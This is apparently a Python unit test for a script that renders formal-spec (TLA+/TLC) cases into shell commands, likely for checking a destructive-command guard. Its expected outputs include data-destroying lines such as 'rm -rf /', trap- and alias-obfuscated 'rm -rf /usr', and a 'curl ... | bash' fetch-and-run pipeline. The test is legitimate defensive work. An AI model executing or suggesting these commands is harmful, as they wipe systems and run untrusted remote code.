import importlib.util
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SPEC = importlib.util.spec_from_file_location("formal_rm", ROOT / "scripts/formal-rm.py")
formal_rm = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(formal_rm)


class Cases(unittest.TestCase):
    def test_reads_cases_tlc_wraps_over_several_lines(self):
        text = '<<"CASE", <<"-r", "/usr">>, 2, 2>>\nnoise\n<< "CASE",\n  <<>>,\n  0,\n  1 >>\n'
        self.assertEqual(formal_rm.parse_cases(text), [(["-r", "/usr"], 2, 2), ([], 0, 1)])

    def test_collects_constants_from_every_configuration(self):
        found = formal_rm.constants("RmTarget")
        self.assertIn("@(usr|home)", found["Segs"])
        self.assertIn("{usr,tmp}", found["Segs"])
        self.assertIn("~al", found["Starts"])


class Render(unittest.TestCase):
    def test_commands(self):
        for spec, words, command in [
            ("RmFlags", ["-r", "--", "/usr"], "rm -r -- /usr"),
            ("RmTarget", ["/"], "rm -rf /"),
            ("RmTarget", ["/", "mnt", "*"], "rm -rf /mnt/*"),
            ("RmTarget", ["~", "p"], "rm -rf ~/p"),
            ("FindExpr", ["(", "x", ")", "-delete"], r"find /usr \( -name x \) -delete"),
            ("FindExpr", ["*", "exec"], "find /usr -name '*' -exec rm -rf {} +"),
            (
                "FindTarget",
                ["-depth", "/", "path /usr/*", "name usr", "-delete"],
                "find -depth / -path '/usr/*' -name usr -delete",
            ),
            ("ShellState", ["none", "a", ";", "b", "|", "c"], "a ; b | c"),
            ("ShellState", ["first", "a", ";", "b", "|", "c"], "( a ; b ) | c"),
            ("ShellState", ["last", "a", ";", "b", "|", "c"], "a ; ( b | c )"),
            ("RmSource", ["file", "xargs", "none", "/usr"], "cat list-usr | xargs rm -rf"),
            ("RmSource", ["literal", "argument", "trap", "/usr"], "trap 'rm -rf /usr' EXIT"),
            (
                "StreamFlow",
                ["{", "echo", ";", "true", ">", ";", "true", "|", "bash", "<"],
                "{ echo 'rm -rf /usr' ; true; } > f ; { true | bash; } < f",
            ),
            (
                "StreamFlow",
                ["(", "curl", "|", "cat", "", "|", "bash s", ";", "bash f", ""],
                "( curl http://h/i | cat ) | ( bash s ; bash f ) 3< s",
            ),
            (
                "StreamFlow",
                ["{", "echo n", ";", "true", "3>", "|", "bash < s", ";", "true", "<"],
                "{ echo 'rm -rf /usr' > n ; true; } 3> n | { bash < s ; true; } < f",
            ),
            (
                "AliasChain",
                ["", "b", " ", "true; ", "rm", "", "", "c", "", "c"],
                "alias a='b '\nalias b='true; rm -rf'\nalias c='c'\na c /usr",
            ),
            ("RmClimb", ["sub", "..", "/build", "argument"], 'rm -rf "$(cd .. && pwd)/build"'),
            ("RmClimb", ["sub", "..", "/*", "moved later"],
             'X="$(cd .. && pwd)"; cd /usr/bin; rm -rf "$X"/*'),
        ]:
            self.assertEqual(formal_rm.render(spec, words), command)


if __name__ == "__main__":
    unittest.main()
